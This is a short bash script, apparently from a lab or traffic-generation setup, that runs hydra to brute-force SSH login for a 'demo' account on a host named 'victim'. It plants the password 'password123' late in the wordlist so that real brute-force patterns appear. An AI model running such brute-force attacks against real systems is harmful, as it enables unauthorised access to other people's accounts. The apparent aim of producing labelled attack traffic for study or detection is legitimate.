#!/bin/bash
# SSH brute force against the "demo" account -- wordlist.txt has the real
# password ("password123") near the end, so hydra fails several times first
# (matching real brute-force flow patterns) before it succeeds.
set -e
hydra -l demo -P /attack_scripts/wordlist.txt -t 4 ssh://victim
